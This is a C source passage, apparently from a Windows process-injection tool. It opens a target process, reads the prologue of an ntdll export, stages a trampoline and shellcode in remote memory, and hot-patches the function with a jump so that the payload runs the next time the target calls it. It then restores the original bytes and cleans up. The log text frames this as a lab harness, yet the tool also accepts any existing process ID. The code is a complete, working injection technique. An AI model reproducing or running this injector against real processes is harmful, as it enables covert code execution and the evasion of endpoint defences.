            free((void *)sc);
        }
        return 2;
    }

    if (target_pid == 0) {
        if (!spawn_victim(victim_wait, victim_mode, &pi)) {
            goto cleanup;
        }
        spawned = TRUE;
        target_pid = pi.dwProcessId;
        printf("[+] spawned victim pid=%lu tid=%lu mode=%ls\n",
               (unsigned long)target_pid, (unsigned long)pi.dwThreadId,
               victim_mode_name(victim_mode));
        if (victim_mode == VICTIM_MODE_DELAY) {
            printf("[*] lab victim precondition: --victim-mode delay loops calling "
                   "ntdll!NtDelayExecution every %u ms (test harness only, not a generic "
                   "real target)\n", (unsigned)VICTIM_DELAY_MS);
        } else {
            printf("[*] lab victim precondition: --victim-mode sleep loops calling "
                   "kernel32!Sleep(%u), which reaches ntdll!NtDelayExecution (test harness "
                   "only, not a generic real target)\n", (unsigned)VICTIM_DELAY_MS);
        }
        Sleep(150);
    }
    printf("[+] target pid: %lu%s\n", (unsigned long)target_pid,
           spawned ? " (spawned victim)" : " (existing process)");
    if (!spawned) {
        printf("[*] real target: --pid %lu; the target must already call ntdll!%s often "
               "(use --function NAME to choose another export) and have a prologue compatible "
               "with a %d-byte jump patch\n", (unsigned long)target_pid, function_name,
               PATCH_JUMP_LEN);
        printf("[*] required access: PROCESS_VM_OPERATION|PROCESS_VM_WRITE|PROCESS_VM_READ|"
               "PROCESS_QUERY_INFORMATION|SYNCHRONIZE\n");
    }

    /* 1. Open target process (no PROCESS_CREATE_THREAD). */
    h_proc = OpenProcess(PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
                         PROCESS_QUERY_INFORMATION | SYNCHRONIZE, FALSE, target_pid);
    if (!h_proc) {
        fprintf(stderr, "[-] OpenProcess(%lu) failed (error %lu)\n",
                (unsigned long)target_pid, GetLastError());
        goto cleanup;
    }
    printf("[+] OpenProcess: success (no PROCESS_CREATE_THREAD)\n");

    /* 2. Resolve remote ntdll!function address via module base + export offset. */
    if (!find_remote_module_base(target_pid, L"ntdll.dll",
                                 &remote_ntdll_base, &remote_ntdll_size)) {
        fprintf(stderr, "[-] ntdll.dll not found in target pid %lu module list\n",
                (unsigned long)target_pid);
        goto cleanup;
    }
    if (!resolve_remote_export_offset(function_name, &local_ntdll, &export_offset)) {
        goto cleanup;
    }
    remote_function = remote_ntdll_base + export_offset;
    printf("[+] remote ntdll!%s: target ntdll=0x%p (size 0x%lx) local ntdll=0x%p "
           "offset=0x%llx -> 0x%p\n",
           function_name, (void *)(ULONG_PTR)remote_ntdll_base,
           (unsigned long)remote_ntdll_size, (void *)local_ntdll,
           (unsigned long long)export_offset, (void *)(ULONG_PTR)remote_function);

    /* 3. Read remote prologue and decode complete instructions until >= 14 bytes. */
    if (!ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)remote_function,
                           orig_prologue, sizeof(orig_prologue), &written) ||
        written < PATCH_JUMP_LEN) {
        fprintf(stderr, "[-] ReadProcessMemory(prologue at 0x%p) failed or short "
                        "(error %lu, read %lu)\n",
                (void *)(ULONG_PTR)remote_function, GetLastError(),
                (unsigned long)written);
        goto cleanup;
    }
    printf("[*] original ntdll!%s prologue bytes:", function_name);
    for (i = 0; i < 32; i++) {
        printf(" %02x", orig_prologue[i]);
    }
    printf("\n");

    {
        size_t off = 0;
        int insn_index = 0;
        while (off < PATCH_JUMP_LEN) {
            InsnDecode dec;
            if (off >= sizeof(orig_prologue) || off >= written) {
                fprintf(stderr, "[-] prologue decoding ran past available bytes\n");
                goto cleanup;
            }
            dec = decode_insn(orig_prologue + off, (size_t)written - off);
            if (!dec.valid || dec.len <= 0) {
                fprintf(stderr, "[-] unsupported prologue instruction at +0x%lx "
                                "(byte 0x%02x); refusing to patch mid-instruction\n",
                        (unsigned long)off, orig_prologue[off]);
                goto cleanup;
            }
            printf("    insn[%d] +0x%02lx len=%d:", insn_index, (unsigned long)off,
                   dec.len);
            for (i = 0; i < dec.len; i++) {
                printf(" %02x", orig_prologue[off + (size_t)i]);
            }
            if (dec.rip_relative) {
                printf(" (RIP-relative)");
            }
            if (dec.unsafe) {
                printf(" (control-flow)");
            }
            printf("\n");
            if (dec.rip_relative || dec.unsafe) {
                fprintf(stderr, "[-] prologue at 0x%p has an instruction unsuitable for "
                                "copying into a trampoline at +0x%lx (RIP-relative or "
                                "control-flow); aborting without patching\n",
                        (void *)(ULONG_PTR)remote_function, (unsigned long)off);
                goto cleanup;
            }
            if (off + (size_t)dec.len > MAX_PROLOGUE_BYTES) {
                fprintf(stderr, "[-] stolen prologue span exceeds %d bytes\n",
                        MAX_PROLOGUE_BYTES);
                goto cleanup;
            }
            off += (size_t)dec.len;
            insn_index++;
        }
        patch_len = off;
    }
    if (patch_len < PATCH_JUMP_LEN || patch_len > MAX_PROLOGUE_BYTES) {
        fprintf(stderr, "[-] invalid stolen prologue length %lu\n",
                (unsigned long)patch_len);
        goto cleanup;
    }
    printf("[+] prologue decoded: %lu byte(s) stolen across complete instructions "
           "(patch boundary at %s+0x%lx)\n",
           (unsigned long)patch_len, function_name, (unsigned long)patch_len);

    /* 4. Allocate executable staging buffer and writable marker/guard buffer. */
    tramp_len = 0; /* computed after allocation because it embeds absolute addresses */
    {
        SIZE_T tramp_upper = TRAMPOLINE_MAX;
        SIZE_T shell_upper = (SIZE_T)align_up_u64((ULONGLONG)sc_size, 16);
        exec_buf_size = (SIZE_T)align_up_u64((ULONGLONG)(tramp_upper + shell_upper), 0x1000);
        data_buf_size = 0x1000;
    }
    exec_buf = VirtualAllocEx(h_proc, NULL, exec_buf_size,
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!exec_buf) {
        fprintf(stderr, "[-] VirtualAllocEx(exec staging %lu bytes) failed (error %lu)\n",
                (unsigned long)exec_buf_size, GetLastError());
        goto cleanup;
    }
    data_buf = VirtualAllocEx(h_proc, NULL, data_buf_size,
                              MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!data_buf) {
        fprintf(stderr, "[-] VirtualAllocEx(data marker/guard) failed (error %lu)\n",
                GetLastError());
        goto cleanup;
    }
    printf("[+] remote staging allocated: exec=0x%p (%lu bytes RW->RX), "
           "data=0x%p (%lu bytes RW)\n",
           exec_buf, (unsigned long)exec_buf_size,
           data_buf, (unsigned long)data_buf_size);

    {
        ULONGLONG exec_base = (ULONGLONG)(ULONG_PTR)exec_buf;
        ULONGLONG shell_addr;
        ULONGLONG marker_addr = (ULONGLONG)(ULONG_PTR)data_buf;
        ULONGLONG guard_addr = marker_addr + 4;
        ULONGLONG return_addr = remote_function + (ULONGLONG)patch_len;

        /* Trampoline length does not depend on the embedded addresses, so use a
         * placeholder first to compute where the shellcode will live. */
        tramp_len = build_trampoline(trampoline, sizeof(trampoline),
                                     exec_base, marker_addr, guard_addr,
                                     return_addr, orig_prologue, patch_len);
        shell_addr = exec_base + align_up_u64((ULONGLONG)tramp_len, 16);
        tramp_len = build_trampoline(trampoline, sizeof(trampoline),
                                     shell_addr, marker_addr, guard_addr,
                                     return_addr, orig_prologue, patch_len);
        if (tramp_len + sc_size > exec_buf_size) {
            fprintf(stderr, "[-] trampoline+shellcode (%lu bytes) exceeds exec buffer\n",
                    (unsigned long)(tramp_len + sc_size));
            goto cleanup;
        }

        staged_size = align_up_u64((ULONGLONG)tramp_len, 16) +
                      align_up_u64((ULONGLONG)sc_size, 16);
        staged = (BYTE *)calloc(1, staged_size);
        if (!staged) {
            fprintf(stderr, "[-] out of memory building staged trampoline/shellcode\n");
            goto cleanup;
        }
        memcpy(staged, trampoline, tramp_len);
        memcpy(staged + align_up_u64((ULONGLONG)tramp_len, 16), sc, sc_size);

        if (!WriteProcessMemory(h_proc, exec_buf, staged, staged_size, &written) ||
            written != staged_size) {
            fprintf(stderr, "[-] WriteProcessMemory(trampoline+shellcode) failed "
                            "(error %lu, %lu/%lu)\n",
                    GetLastError(), (unsigned long)written, (unsigned long)staged_size);
            goto cleanup;
        }
        {
            BYTE zeros[16384];
            SIZE_T zsize = data_buf_size < sizeof(zeros) ? data_buf_size : sizeof(zeros);
            ZeroMemory(zeros, zsize);
            if (!WriteProcessMemory(h_proc, data_buf, zeros, zsize, &written) ||
                written != zsize) {
                fprintf(stderr, "[-] WriteProcessMemory(marker/guard) failed (error %lu)\n",
                        GetLastError());
                goto cleanup;
            }
        }
        {
            DWORD old_exec_prot = 0;
            if (!VirtualProtectEx(h_proc, exec_buf, exec_buf_size,
                                  PAGE_EXECUTE_READ, &old_exec_prot)) {
                fprintf(stderr, "[-] VirtualProtectEx(exec RW->RX) failed (error %lu)\n",
                        GetLastError());
                goto cleanup;
            }
        }
        printf("[+] staged trampoline at 0x%p (%lu bytes) and shellcode at 0x%p "
               "(%lu bytes), marker=0x%p guard=0x%p; exec page set RX\n",
               (void *)(ULONG_PTR)exec_base, (unsigned long)tramp_len,
               (void *)(ULONG_PTR)shell_addr, (unsigned long)sc_size,
               (void *)(ULONG_PTR)marker_addr, (void *)(ULONG_PTR)guard_addr);
        printf("[*] trampoline: save flags/args -> guard check -> call payload -> "
               "write marker -> restore args/flags -> stolen %lu byte(s) -> jmp 0x%p\n",
               (unsigned long)patch_len, (void *)(ULONG_PTR)return_addr);

        /* 5. Build the in-place patch: absolute indirect jmp + NOP padding. */
        ZeroMemory(patch_bytes, sizeof(patch_bytes));
        patch_bytes[0] = 0xFF;
        patch_bytes[1] = 0x25;
        patch_bytes[2] = 0x00;
        patch_bytes[3] = 0x00;
        patch_bytes[4] = 0x00;
        patch_bytes[5] = 0x00;
        for (i = 0; i < 8; i++) {
            patch_bytes[6 + i] = (BYTE)((exec_base >> (i * 8)) & 0xFF);
        }
        for (i = 14; i < (int)patch_len; i++) {
            patch_bytes[i] = 0x90; /* NOP */
        }

        /* 6. Change function page protection and write patch. */
        if (!VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                              PAGE_EXECUTE_READWRITE, &func_old_protect)) {
            fprintf(stderr, "[-] VirtualProtectEx(0x%p, %lu, PAGE_EXECUTE_READWRITE) failed "
                            "(error %lu)\n",
                    (void *)(ULONG_PTR)remote_function, (unsigned long)patch_len,
                    GetLastError());
            goto cleanup;
        }
        if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)remote_function,
                                patch_bytes, patch_len, &written) ||
            written != patch_len) {
            DWORD tmp_prot = 0;
            fprintf(stderr, "[-] WriteProcessMemory(function patch at 0x%p) failed "
                            "(error %lu, wrote %lu/%lu)\n",
                    (void *)(ULONG_PTR)remote_function, GetLastError(),
                    (unsigned long)written, (unsigned long)patch_len);
            VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                             func_old_protect, &tmp_prot);
            goto cleanup;
        }
        patch_applied = 1;
        {
            DWORD tmp_prot = 0;
            if (!VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                                  func_old_protect, &tmp_prot)) {
                fprintf(stderr, "[-] warning: failed to restore function page protection "
                                "0x%lx after patch (error %lu)\n",
                        (unsigned long)func_old_protect, GetLastError());
            }
        }
        printf("[+] patched ntdll!%s at 0x%p (%lu bytes; old protect=0x%lx):",
               function_name, (void *)(ULONG_PTR)remote_function,
               (unsigned long)patch_len, (unsigned long)func_old_protect);
        for (i = 0; i < (int)patch_len; i++) {
            printf(" %02x", patch_bytes[i]);
        }
        printf("\n[+] patch installed (jmp [rip+0] -> trampoline 0x%p); waiting for target "
               "to call ntdll!%s naturally\n",
               (void *)(ULONG_PTR)exec_base, function_name);
    }

    /* 7. Wait for execution / marker or process exit. */
    if (result_check && strcmp(result_check, "exit_error") == 0) {
        wait_res = WaitForSingleObject(h_proc, timeout_ms);
        if (wait_res == WAIT_TIMEOUT) {
            fprintf(stderr, "[-] target did not call ntdll!%s within %lu ms "
                            "(precondition missing or payload did not exit)\n",
                    function_name, (unsigned long)timeout_ms);
            goto cleanup;
        }
        if (wait_res != WAIT_OBJECT_0) {
            fprintf(stderr, "[-] WaitForSingleObject failed (result %lu, error %lu)\n",
                    (unsigned long)wait_res, GetLastError());
            goto cleanup;
        }
        process_exited = 1;
        GetExitCodeProcess(h_proc, &process_code);
        printf("[+] target process exited, exit code=%lu\n", (unsigned long)process_code);
        if (process_code != 42) {
            fprintf(stderr, "[-] expected target exit code 42, got %lu\n",
                    (unsigned long)process_code);
            goto cleanup;
        }
        printf("[+] verified target terminated by shellcode executed from patched "
               "ntdll!%s with exit code 42\n", function_name);
    } else {
        int exited_during_wait = 0;
        if (!wait_for_marker(h_proc, data_buf, timeout_ms, &exited_during_wait)) {
            if (exited_during_wait) {
                process_exited = 1;
                GetExitCodeProcess(h_proc, &process_code);
                fprintf(stderr, "[-] target process exited before completion marker "
                                "(exit code %lu)\n", (unsigned long)process_code);
            } else {
                fprintf(stderr, "[-] target did not call ntdll!%s / execute payload within "
                                "%lu ms (required precondition: target must call the patched "
                                "function; try --function NAME for a function this target "
                                "calls frequently)\n",
                        function_name, (unsigned long)timeout_ms);
            }
            goto cleanup;
        }
        marker_seen = 1;
        printf("[+] target called ntdll!%s: trampoline ran payload and wrote completion "
               "marker 0x%08lx\n", function_name, (unsigned long)COMPLETION_MARKER);

        /* 8. Restore the original prologue bytes and protection immediately so
         * the next call to the function takes the unpatched path. The current
         * trampoline invocation only jumps to function+stolen_len (outside the
         * patched span), so restoring now is safe. */
        {
            DWORD tmp_prot = 0;
            if (!VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                                  PAGE_EXECUTE_READWRITE, &tmp_prot)) {
                fprintf(stderr, "[-] VirtualProtectEx(function restore) failed (error %lu)\n",
                        GetLastError());
                goto cleanup;
            }
            if (!WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)remote_function,
                                    orig_prologue, patch_len, &written) ||
                written != patch_len) {
                fprintf(stderr, "[-] WriteProcessMemory(restore original prologue) failed "
                                "(error %lu, wrote %lu/%lu)\n",
                        GetLastError(), (unsigned long)written, (unsigned long)patch_len);
                goto cleanup;
            }
            patch_restored = 1;
            if (!VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                                  func_old_protect, &tmp_prot)) {
                fprintf(stderr, "[-] warning: failed to restore original protection 0x%lx "
                                "after prologue restore (error %lu)\n",
                        (unsigned long)func_old_protect, GetLastError());
            }
            {
                BYTE verify[MAX_PROLOGUE_BYTES];
                SIZE_T rd = 0;
                if (ReadProcessMemory(h_proc, (LPCVOID)(ULONG_PTR)remote_function,
                                      verify, patch_len, &rd) &&
                    rd == patch_len &&
                    memcmp(verify, orig_prologue, patch_len) == 0) {
                    printf("[+] restored original ntdll!%s prologue (%lu bytes verified) "
                           "and protection 0x%lx\n",
                           function_name, (unsigned long)patch_len,
                           (unsigned long)func_old_protect);
                } else {
                    fprintf(stderr, "[-] restored prologue read-back verification failed\n");
                    goto cleanup;
                }
            }
        }

        /* Let the current trampoline invocation finish restoring registers and
         * jumping back before verifying/freeing the staged buffers. */
        Sleep(15);

        /* 9. Free staged buffers now that the trampoline has finished. */
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
            printf("[+] target process exited after payload, exit code=%lu\n",
                   (unsigned long)process_code);
        } else {
            printf("[+] target process still running; original function restored\n");
        }

        /* 10. Verify payload side effect. */
        if (result_check && strcmp(result_check, "create_temp_file") == 0) {
            WCHAR path[MAX_PATH + 64];
            char path_ascii[MAX_PATH + 128];
            if (build_temp_file_path(path, sizeof(path) / sizeof(path[0]), target_pid) &&
                GetFileAttributesW(path) != INVALID_FILE_ATTRIBUTES) {
                wide_to_narrow(path, path_ascii, sizeof(path_ascii));
                printf("[+] verified temp file created: %s\n", path_ascii);
            } else {
                fprintf(stderr, "[-] expected temp file not found for pid %lu\n",
                        (unsigned long)target_pid);
                goto cleanup;
            }
        } else if (result_check && strcmp(result_check, "print_message") == 0) {
            if (spawned) {
                printf("[+] print_message executed (output appears on inherited stdout)\n");
            } else {
                printf("[*] print_message executed on existing --pid target; delivery is not "
                       "remotely verifiable (use create_temp_file to verify)\n");
            }
        } else {
            printf("[+] shellcode executed and returned to the trampoline/function\n");
        }
    }

    rc = 0;

cleanup:
    if (patch_applied && !patch_restored && h_proc && !process_exited) {
        if (WaitForSingleObject(h_proc, 0) == WAIT_OBJECT_0) {
            process_exited = 1;
            GetExitCodeProcess(h_proc, &process_code);
        }
    }
    if (patch_applied && !patch_restored && h_proc && !process_exited) {
        DWORD tmp_prot = 0;
        if (VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                             PAGE_EXECUTE_READWRITE, &tmp_prot)) {
            if (WriteProcessMemory(h_proc, (LPVOID)(ULONG_PTR)remote_function,
                                   orig_prologue, patch_len, &written) &&
                written == patch_len) {
                DWORD tmp2 = 0;
                VirtualProtectEx(h_proc, (LPVOID)(ULONG_PTR)remote_function, patch_len,
                                 func_old_protect, &tmp2);
                patch_restored = 1;
                printf("[*] cleanup: restored original ntdll!%s prologue bytes\n",
                       function_name);
            } else {
                fprintf(stderr, "[-] cleanup: failed to restore ntdll!%s prologue "
                                "(error %lu)\n", function_name, GetLastError());
            }
        } else {
            fprintf(stderr, "[-] cleanup: failed to make function page writable for restore "
                            "(error %lu)\n", GetLastError());
        }
    }

    if (h_proc && !process_exited) {
        int safe_to_free = marker_seen || !patch_applied;
        if (!safe_to_free) {
            /* The target might currently be inside the trampoline even though we
             * did not observe a marker (for example shellcode that never returns).
             * Restore the prologue first, then give a short grace window. */
            Sleep(100);
            {
                DWORD marker = 0;
                SIZE_T rd = 0;
                if (data_buf &&
                    ReadProcessMemory(h_proc, data_buf, &marker, sizeof(marker), &rd) &&
                    rd == sizeof(marker) && marker == COMPLETION_MARKER) {
                    marker_seen = 1;
                    safe_to_free = 1;
                }
            }
        }
        if (safe_to_free) {
            if (exec_buf && VirtualFreeEx(h_proc, exec_buf, 0, MEM_RELEASE)) {
                printf("[*] cleanup: freed staged exec buffer 0x%p\n", exec_buf);
            } else if (exec_buf) {
                fprintf(stderr, "[-] cleanup: VirtualFreeEx(exec 0x%p) failed (error %lu)\n",
                        exec_buf, GetLastError());
            }
            if (data_buf && VirtualFreeEx(h_proc, data_buf, 0, MEM_RELEASE)) {
                printf("[*] cleanup: freed staged data buffer 0x%p\n", data_buf);
            } else if (data_buf) {
                fprintf(stderr, "[-] cleanup: VirtualFreeEx(data 0x%p) failed (error %lu)\n",
                        data_buf, GetLastError());
            }
            exec_buf = NULL;
            data_buf = NULL;
        } else if (spawned && !keep_victim) {
            printf("[*] cleanup: staged buffers exec=0x%p data=0x%p will be reclaimed "
                   "when the spawned victim is terminated\n", exec_buf, data_buf);
        } else {
            printf("[*] cleanup: leaving staged buffers exec=0x%p data=0x%p allocated "
                   "because a target thread may still be inside the trampoline/shellcode\n",
                   exec_buf, data_buf);
        }
    }
    if (h_proc) {
        CloseHandle(h_proc);
    }

    if (spawned && !keep_victim) {
        if (!process_exited && pi.hProcess) {
            printf("[*] cleanup: terminating spawned victim pid=%lu\n",
                   (unsigned long)target_pid);
            TerminateProcess(pi.hProcess, 0);
        }
        if (pi.hThread) {
            CloseHandle(pi.hThread);
        }
        if (pi.hProcess) {
            CloseHandle(pi.hProcess);
        }
    } else if (spawned) {
        if (pi.hThread) {
            CloseHandle(pi.hThread);
        }
        if (pi.hProcess) {
            CloseHandle(pi.hProcess);
        }
    }

    if (!spawned && h_proc == NULL && patch_applied && !patch_restored) {
        printf("[*] cleanup: handles closed; target left with patched prologue\n");
    } else if (!spawned && patch_applied && patch_restored) {
        printf("[*] cleanup: handles closed; existing target left running with original "
               "ntdll!%s prologue restored\n", function_name);
    }

    free(staged);
    if (sc_owned) {
        free((void *)sc);
    }
    return rc;
}
